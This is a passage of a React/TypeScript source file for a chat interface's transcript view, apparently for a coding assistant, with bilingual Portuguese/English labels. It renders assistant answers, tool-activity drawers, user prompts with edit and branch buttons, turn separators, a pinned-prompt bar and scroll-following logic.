                <span key={d.device} className="activity-device">
                  <DeviceIcon vendor={d.vendor} name={d.device} size={13} />
                  <span>{d.device}</span>
                </span>
              ))}
              {devices.length > 2 ? <span>+{devices.length - 2}</span> : null}
            </span>
          ) : null}
          {metaText ? (
            <span className="activity-meta" title={metaText}>
              {metaText}
            </span>
          ) : null}
          {summary.added > 0 || summary.removed > 0 ? (
            <span
              className="tool-diff-stats"
              aria-label={`+${summary.added} -${summary.removed}`}
            >
              {summary.added > 0 ? <span className="tool-stat-add">+{summary.added}</span> : null}
              {summary.removed > 0 ? <span className="tool-stat-del">−{summary.removed}</span> : null}
            </span>
          ) : null}
          {summary.broken > 0 ? (
            <span className="activity-flag fail">
              <X size={12} strokeWidth={2.25} aria-hidden="true" />
              {summary.broken === 1
                ? tr(lang, "1 falhou", "1 failed")
                : tr(lang, `${summary.broken} falharam`, `${summary.broken} failed`)}
            </span>
          ) : null}
          {summary.exited > 0 ? (
            <span className="activity-flag warn">
              <AlertTriangle size={12} strokeWidth={2} aria-hidden="true" />
              {summary.exited === 1
                ? tr(lang, "1 saiu com erro", "1 exited with an error")
                : tr(lang, `${summary.exited} saíram com erro`, `${summary.exited} exited with an error`)}
            </span>
          ) : null}
          <ChevronRight size={14} strokeWidth={2} className="chev" />
        </button>
      </div>

      {live ? <LiveStep item={seg.items[seg.items.length - 1]} tools={seg.tools} nowMs={nowMs} /> : null}

      {drawerOpen ? (
        <div className="activity-drawer-body">
          <div className="activity-timeline">
            {seg.items.map((item, idx) => {
              if (item.kind === "reasoning") {
                return (
                  <InlineThink
                    key={`r-${idx}`}
                    text={item.text}
                    streaming={props.streaming && idx === seg.items.length - 1}
                    startedAt={item.startedAt}
                    finishedAt={item.finishedAt}
                    nowMs={nowMs}
                  />
                );
              }
              if (item.kind === "burst") {
                return (
                  <ToolBurstGroup
                    key={`burst-${item.items[0].tool.id}-${item.items[0].index}`}
                    items={item.items}
                    mode={item.mode}
                    sessionId={props.sessionId}
                    streaming={props.streaming}
                    nowMs={nowMs}
                  />
                );
              }
              return (
                <ToolLine
                  key={`${item.tool.id}-${item.index}`}
                  row={item.tool}
                  sessionId={props.sessionId}
                  nowMs={nowMs}
                />
              );
            })}
          </div>
        </div>
      ) : null}
    </div>
  );
});

const AssistantBlock = memo(function AssistantBlock(props: {
  block: Block & { kind: "assistant" };
  sessionId?: string | null;
  onBranch?: (id: number) => void;
  /** Resends the last prompt (only on the newest failed answer). */
  onRetry?: () => void;
  onCommentDiffLine?: (fileRel: string, line: number | undefined, code: string, note: string) => void;
}) {
  const lang = useLang();
  const b = props.block;
  const segments = useMemo(
    () => segmentTimeline(b),
    [b.timeline, b.tools, b.reasoning, b.text, b.startedAt, b.finishedAt],
  );
  const workCount = useMemo(
    () => segments.filter((s) => s.kind === "work").length,
    [segments],
  );
  const copyText = useMemo(() => {
    if (b.text.trim()) return b.text;
    return segments
      .filter((s): s is ProseSegment => s.kind === "prose")
      .map((s) => s.text)
      .join("\n\n");
  }, [b.text, segments]);

  return (
    // A continuation (a note or a child's card came in between) is the same
    // answer: the copy row waits for the last piece.
    <div className={"msg-assistant" + (b.cont ? " cont" : "")}>
      <div className="msg-body">
        {b.streaming && segments.length === 0 ? (
          <span className="thinking-live" role="status">
            <Brain size={14} strokeWidth={2} />
            <span className="think-label">{tr(lang, "Pensando…", "Thinking…")}</span>
          </span>
        ) : null}
        {segments.map((seg, idx) => {
          const isLast = idx === segments.length - 1;
          if (seg.kind === "work") {
            return (
              <WorkSegmentDrawer
                key={`w-${idx}`}
                segment={seg}
                streaming={b.streaming && isLast}
                fallbackStartedAt={workCount === 1 ? b.startedAt : undefined}
                fallbackFinishedAt={workCount === 1 ? b.finishedAt : undefined}
                sessionId={props.sessionId}
              />
            );
          }
          return (
            <div key={`p-${idx}`} className="msg-answer">
              <CompactionAware text={seg.text} streaming={b.streaming && isLast} />
            </div>
          );
        })}
        {b.error ? (
          <div className="callout danger" role="alert">
            <AlertTriangle size={16} strokeWidth={1.75} />
            <div>
              <strong>A resposta não terminou</strong>
              <p>{b.error}</p>
              {props.onRetry ? (
                <button type="button" className="btn btn-sm" onClick={props.onRetry}>
                  Tentar de novo
                </button>
              ) : null}
            </div>
          </div>
        ) : null}
        {props.sessionId && b.stored && !b.streaming ? (
          <TurnChanges
            sessionId={props.sessionId}
            messageId={b.stored}
            onCommentLine={props.onCommentDiffLine}
          />
        ) : null}
        {copyText && !b.streaming && !b.split ? (
          <div className="msg-actions">
            <CopyButton text={copyText} label={tr(lang, "Copiar", "Copy")} />
            {props.onBranch && b.stored ? (
              <button
                className="copy-btn"
                onClick={() => props.onBranch!(b.stored!)}
                aria-label="Ramificar daqui"
                title="Ramificar daqui: nova conversa com tudo até esta resposta"
              >
                <GitBranch size={14} strokeWidth={2} />
                <span>Ramificar daqui</span>
              </button>
            ) : null}
            {b.stats && (b.stats.ttftMs != null || b.stats.cacheHitPct != null) ? (
              <span
                className="msg-stats"
                title={[
                  b.stats.ttftMs != null ? `TTFT ${b.stats.ttftMs} ms` : null,
                  b.stats.cacheHitPct != null ? `cache ${b.stats.cacheHitPct}%` : null,
                  b.stats.outputTokens != null
                    ? `${b.stats.outputTokens.toLocaleString("pt-BR")} tokens`
                    : null,
                ]
                  .filter(Boolean)
                  .join(" · ")}
              >
                {[
                  b.stats.ttftMs != null ? `${(b.stats.ttftMs / 1000).toFixed(1)}s` : null,
                  b.stats.cacheHitPct != null ? `cache ${b.stats.cacheHitPct}%` : null,
                ]
                  .filter(Boolean)
                  .join(" · ")}
              </span>
            ) : null}
          </div>
        ) : null}
      </div>
    </div>
  );
});


/** One prompt, with its attached images and its "Editar" action. Memoised: it
 * never changes while the answer below it streams. */
const UserRow = memo(function UserRow(props: {
  block: Block & { kind: "user" };
  /** Position among the prompts: the pinned bar finds the row by it. */
  ord: number;
  onEdit?: (id: number, text: string) => void;
}) {
  const lang = useLang();
  const b = props.block;
  const onEdit = props.onEdit;
  // Attached images arrive as `![nome](<path>)` lines (Composer).
  const imgs = useMemo(() => [...b.text.matchAll(USER_IMG)], [b.text]);
  const text = imgs.length ? b.text.replace(USER_IMG, "").trim() : b.text;
  // Mensagem longa (mais de 12 linhas) começa dobrada em 8, com "Mostrar tudo".
  const long = useMemo(() => text.split("\n").length > 12, [text]);
  const [expanded, setExpanded] = useState(false);
  const bodyId = useId();
  const folded = long && !expanded;
  return (
    <div className="msg-user-row" data-uord={props.ord}>
      <div className="msg-user">
        {imgs.length ? (
          <div className="msg-user-imgs">
            {imgs.map((m, j) => (
              <MdImage key={j} src={m[2]} alt={m[1]} />
            ))}
          </div>
        ) : null}
        {text ? (
          <div id={bodyId} className={"msg-user-text" + (folded ? " folded" : "")}>
            <Markdown text={text} streaming={false} />
          </div>
        ) : null}
        {long ? (
          <button
            type="button"
            className="msg-user-more"
            aria-expanded={expanded}
            aria-controls={bodyId}
            onClick={() => setExpanded((v) => !v)}
          >
            <ChevronRight size={14} strokeWidth={2} className="chev" />
            {expanded ? tr(lang, "Mostrar menos", "Show less") : tr(lang, "Mostrar tudo", "Show all")}
          </button>
        ) : null}
      </div>
      <div className="msg-actions">
        <CopyButton text={text || b.text} label={tr(lang, "Copiar", "Copy")} />
        {onEdit && b.id != null ? (
          <button
            className="copy-btn"
            onClick={() => onEdit(b.id!, b.text)}
            aria-label="Editar"
            title="Editar: nova conversa a partir daqui com esta mensagem no campo"
          >
            <Pencil size={14} strokeWidth={2} />
            <span>Editar</span>
          </button>
        ) : null}
      </div>
    </div>
  );
});

/** Closes a turn: when it ended and how long it took, so the next prompt
 * reads as a new start. History rows carry no times: the line alone. */
function TurnEnd({ at, ms }: { at?: number; ms?: number }) {
  const lang = useLang();
  const parts = [tr(lang, "fim do turno", "end of turn")];
  if (at != null) {
    parts.push(new Date(at).toLocaleTimeString(lang === "en" ? "en-US" : "pt-BR", { hour: "2-digit", minute: "2-digit" }));
  }
  if (ms != null && ms >= 1000) parts.push(formatElapsed(ms));
  return (
    <div className="turn-end" role="separator">
      <span>{parts.join(" · ")}</span>
    </div>
  );
}

/** The prompt above the part of the conversation in view, once its bubble
 * has scrolled out of sight (as Hermes pins it): one line, and a click goes
 * back to the whole prompt. Found by geometry on scroll, not by `sticky`:
 * pinned bubbles of different heights would peek out under each other. */
function findPinnedPrompt(box: HTMLElement): number | null {
  const rows = box.querySelectorAll<HTMLElement>(".msg-user-row");
  if (rows.length === 0) return null;
  const top = box.getBoundingClientRect().top;
  // The rows are in document order: the last one whose bottom is above the
  // view is the prompt whose answer is on screen.
  let lo = 0;
  let hi = rows.length - 1;
  let found = -1;
  while (lo <= hi) {
    const mid = (lo + hi) >> 1;
    if (rows[mid].getBoundingClientRect().bottom < top + 4) {
      found = mid;
      lo = mid + 1;
    } else hi = mid - 1;
  }
  if (found < 0) return null;
  // The next prompt is arriving at the top: the bar would cover it.
  const next = rows[found + 1];
  if (next && next.getBoundingClientRect().top < top + 44) return null;
  const ord = Number(rows[found].dataset.uord);
  return Number.isFinite(ord) ? ord : null;
}

function goalStateLabel(sub: string, lang: Lang): { label: string; tone: string } {
  switch (sub) {
    case "start":
      return { label: tr(lang, "objetivo", "goal"), tone: "accent" };
    case "continue":
      return { label: tr(lang, "continuando", "continuing"), tone: "" };
    case "done":
      return { label: tr(lang, "concluído", "done"), tone: "ok" };
    case "blocked":
      return { label: tr(lang, "bloqueado", "blocked"), tone: "warn" };
    case "cancelled":
      return { label: tr(lang, "cancelado", "cancelled"), tone: "" };
    case "failed":
      return { label: tr(lang, "falhou", "failed"), tone: "danger" };
    default:
      return { label: sub, tone: "" };
  }
}

export const Transcript = memo(function Transcript(props: {
  blocks: Block[];
  tail?: React.ReactNode;
  sessionId?: string | null;
  /** A turn is running: no edit/branch until it lands. */
  busy?: boolean;
  onEdit?: (id: number, text: string) => void;
  onBranch?: (id: number) => void;
  /** "Tentar de novo" on the newest failed answer. */
  onRetry?: () => void;
  onCommentDiffLine?: (fileRel: string, line: number | undefined, code: string, note: string) => void;
  /** Above the first block: history paging / load error. */
  head?: React.ReactNode;
}) {
  const lang = useLang();
  const box = useRef<HTMLDivElement>(null);
  const pinned = useRef(true);
  const lastTop = useRef(0);
  const lastHeight = useRef(0);
  const scrollRafRef = useRef<number | null>(null);
  const [away, setAway] = useState(false);
  const [pin, setPin] = useState<number | null>(null);
  const pinRafRef = useRef<number | null>(null);
  const prompts = useMemo(
    () => props.blocks.flatMap((b) => (b.kind === "user" ? [b.text] : [])),
    [props.blocks],
  );
  // Same sessions, same object: a streamed token must not redraw every row.
  const termsRef = useRef<Terms>(NO_TERMS);
  const terms = useMemo(() => {
    const next = termsOf(props.blocks);
    const same =
      next.size === termsRef.current.size &&
      [...next].every(([id, t]) => {
        const was = termsRef.current.get(id);
        return was?.device === t.device && was.vendor === t.vendor;
      });
    if (!same) termsRef.current = next;
    return termsRef.current;
  }, [props.blocks]);
  const onEdit = props.busy ? undefined : props.onEdit;
  const onBranch = props.busy ? undefined : props.onBranch;
  const onRetry = props.busy ? undefined : props.onRetry;
  let lastAssistant = -1;
  for (let i = props.blocks.length - 1; i >= 0; i--) {
    if (props.blocks[i].kind === "assistant") {
      lastAssistant = i;
      break;
    }
  }

  useEffect(() => {
    const el = box.current;
    if (!el) return;
    const onScroll = () => {
      const top = el.scrollTop;
      const near = el.scrollHeight - top - el.clientHeight < 80;
      // Only scrolling up lets go of the end. Content that grew between our
      // scroll to the end and its event (a tall block drawn for the first
      // time) left the view short of the end with nobody moving it, and the
      // view stopped following the answer.
      // Nor is content that shrank (the activity folding when the turn ends):
      // the browser moved the view up, not the person.
      const shrank = el.scrollHeight < lastHeight.current;
      lastHeight.current = el.scrollHeight;
      pinned.current = near || (pinned.current && (shrank || top >= lastTop.current - 1));
      lastTop.current = top;
      setAway(!pinned.current);
      if (pinRafRef.current === null) {
        pinRafRef.current = requestAnimationFrame(() => {
          pinRafRef.current = null;
          setPin(findPinnedPrompt(el));
        });
      }
    };
    el.addEventListener("scroll", onScroll, { passive: true });
    return () => {
      el.removeEventListener("scroll", onScroll);
      if (pinRafRef.current !== null) cancelAnimationFrame(pinRafRef.current);
      pinRafRef.current = null;
    };
  }, []);

  // A prompt just sent: follow it even when the view was scrolled up.
  const userCount = props.blocks.reduce((n, b) => n + (b.kind === "user" ? 1 : 0), 0);
  const lastUserCount = useRef(userCount);
  if (userCount > lastUserCount.current) pinned.current = true;
  lastUserCount.current = userCount;

  // Scroll only the transcript: scrollIntoView would also move every
  // overflow:hidden ancestor (the sheet, the shell) and shift the layout.
  // Coalesce multiple calls per frame (blocks delta + ResizeObserver) into one rAF.
  const toEnd = useCallback(() => {
    if (!pinned.current || scrollRafRef.current !== null) return;
    scrollRafRef.current = requestAnimationFrame(() => {
      scrollRafRef.current = null;
      const el = box.current;
      if (el && pinned.current) el.scrollTop = el.scrollHeight;
    });
  }, []);

  useEffect(() => {
    toEnd();
  }, [props.blocks, props.tail, toEnd]);

  // An image that finishes loading grows the stack without a new block;
  // keep the view pinned to the bottom when it was there.
  useEffect(() => {
    const stack = box.current?.firstElementChild;
    if (!stack) return;
    const ro = new ResizeObserver(toEnd);
    ro.observe(stack);
    return () => {
      ro.disconnect();
      if (scrollRafRef.current !== null) {
        cancelAnimationFrame(scrollRafRef.current);
        scrollRafRef.current = null;
      }
    };
  }, [toEnd]);

  return (
    <TermsContext.Provider value={terms}>
    <div className="transcript-wrap">
      <div className="transcript" ref={box}>
        <div className="stack">
          {props.head}
          {props.blocks.length === 0 && !props.head ? (
            <div className="convo-empty">
              <ZerithMark size={32} />
              <p>Conversa vazia. Escreva abaixo para começar; use / para comandos e @ para citar arquivos.</p>
            </div>
          ) : null}
          {(() => {
            let aOrd = 0;
            let uOrd = 0;
            let nOrd = 0;
            const showBusyPlaceholder = Boolean(
              props.busy && !props.blocks.some((b) => b.kind === "assistant" && b.streaming),
            );

            const rendered: ReactNode[] = [];
            // The turn being walked: from a prompt to the block before the next.
            let turnAnswered = false;
            let turnLive = false;
            let turnStart: number | undefined;
            let turnEnd: number | undefined;
            const closeTurn = (atEnd: boolean) => {
              if (turnAnswered && !turnLive && !(atEnd && props.busy)) {
                rendered.push(
                  <TurnEnd
                    key={`end-${uOrd}`}
                    at={turnEnd}
                    ms={turnStart != null && turnEnd != null ? turnEnd - turnStart : undefined}
                  />,
                );
              }
              turnAnswered = false;
              turnLive = false;
              turnStart = undefined;
              turnEnd = undefined;
            };
            for (let i = 0; i < props.blocks.length; i++) {
              const b = props.blocks[i];
              if (b.kind === "assistant") {
                turnAnswered = true;
                if (b.streaming) turnLive = true;
                if (b.startedAt != null) turnStart = Math.min(turnStart ?? b.startedAt, b.startedAt);
                if (b.finishedAt != null) turnEnd = Math.max(turnEnd ?? b.finishedAt, b.finishedAt);
              }
              // A block the event did not touch keeps its reference, so `memo`
              // skips it: only the answer being written is re-rendered. Keying
              // by per-kind ordinal keeps keys stable across streaming→stored
              // transitions and borrowIds while preventing cross-kind collisions.
              if (b.kind === "user") {
                closeTurn(false);
                const ord = uOrd++;
                rendered.push(<UserRow key={`u-${ord}`} block={b} ord={ord} onEdit={onEdit} />);
                continue;
              }
              if (b.kind === "subagent") {
                const group: SubagentBlock[] = [b];
                while (i + 1 < props.blocks.length && props.blocks[i + 1].kind === "subagent") {
                  i += 1;
                  group.push(props.blocks[i] as SubagentBlock);
                }
                rendered.push(<SubagentGroup key={`subg-${group[0].id}`} blocks={group} />);
                continue;
              }
              if (b.kind === "note" && b.btw) {
                rendered.push(<BtwNote key={`btw-${b.btw.id}`} btw={b.btw} />);
                continue;
              }
              if (b.kind === "note" && b.learned?.length) {
                rendered.push(<LearnedNote key={`n-${nOrd++}`} text={b.text} items={b.learned} />);
                continue;
              }
              if (b.kind === "note" && b.summary) {
                rendered.push(<SummaryNote key={`n-${nOrd++}`} text={b.text} />);
                continue;
              }
              if (b.kind === "note") {
                const goalBadge = b.sub ? goalStateLabel(b.sub, lang) : null;
                rendered.push(
                  <div key={`n-${nOrd++}`} className={"msg-note" + (b.queued != null ? " queued" : "")}>
                    <Info size={14} strokeWidth={2} />
                    {goalBadge ? (
                      <span className={"badge msg-note-badge" + (goalBadge.tone ? " " + goalBadge.tone : "")}>
                        {goalBadge.label}
                      </span>
                    ) : null}
                    <CompactionAware text={b.text} streaming={false} />
                  </div>,
                );
                continue;
              }
              rendered.push(
                <AssistantBlock
                  key={`a-${aOrd++}`}
                  block={b}
                  sessionId={props.sessionId}
                  onBranch={onBranch}
                  onRetry={i === lastAssistant && b.error ? onRetry : undefined}
                  onCommentDiffLine={props.onCommentDiffLine}
                />,
              );
            }
            closeTurn(true);
            return (
              <>
                {rendered}
                {/*
                  The answer block is born on the first event, so a slow turn used to
                  look frozen: the dots stand in for it while the turn is running.
                */}
                {showBusyPlaceholder ? (
                  <AssistantBlock
                    key={`a-${aOrd}`}
                    block={{ kind: "assistant", text: "", reasoning: "", tools: [], streaming: true }}
                    sessionId={props.sessionId}
                  />
                ) : null}
              </>
            );
          })()}
          {props.tail}
        </div>
      </div>
      {prompts.length >= 2 ? (
        <nav
          className="turn-rail"
          aria-label={tr(lang, "Navegação de turnos", "Turn navigation")}
        >
          {(() => {
            const startIdx = Math.max(0, prompts.length - 16);
            const activeIdx = pin ?? prompts.length - 1;
            return prompts.slice(startIdx).map((txt, offset) => {
              const idx = startIdx + offset;
              const headline = promptHeadline(txt) || tr(lang, "(imagem)", "(image)");
              return (
                <button
                  key={idx}
                  type="button"
                  className={"turn-rail-dot" + (idx === activeIdx ? " on" : "")}
                  title={`#${idx + 1}: ${headline}`}
                  aria-label={tr(lang, `Ir para pedido ${idx + 1}`, `Jump to prompt ${idx + 1}`)}
                  onClick={() => {
                    const el = box.current;
                    const row = el?.querySelector<HTMLElement>(`.msg-user-row[data-uord="${idx}"]`);
                    if (!el || !row) return;
                    const delta =
                      row.getBoundingClientRect().top - el.getBoundingClientRect().top - 16;
                    el.scrollTo({ top: el.scrollTop + delta, behavior: "smooth" });
                  }}
                />
              );
            });
          })()}
        </nav>
      ) : null}
      {pin != null && prompts[pin] != null ? (
        <div className="pinned-prompt-wrap">
          <button
            type="button"
            className="pinned-prompt"
            title={tr(lang, "Voltar ao pedido", "Back to the prompt")}
            onClick={() => {
              const el = box.current;
              const row = el?.querySelector<HTMLElement>(`.msg-user-row[data-uord="${pin}"]`);
              if (!el || !row) return;
              el.scrollTop += row.getBoundingClientRect().top - el.getBoundingClientRect().top - 16;
            }}
          >
            <CornerLeftUp size={13} strokeWidth={2} aria-hidden />
            <span>{promptHeadline(prompts[pin]) || tr(lang, "(imagem)", "(image)")}</span>
          </button>
        </div>
      ) : null}
      {away ? (
        <button
          type="button"
          className="btn btn-sm transcript-end"
          onClick={() => {
            const el = box.current;
            if (!el) return;
            pinned.current = true;
            setAway(false);
            el.scrollTop = el.scrollHeight;
          }}
        >
          {tr(lang, "Ir para o fim", "Jump to bottom")}
        </button>
      ) : null}
    </div>
    </TermsContext.Provider>
  );
});
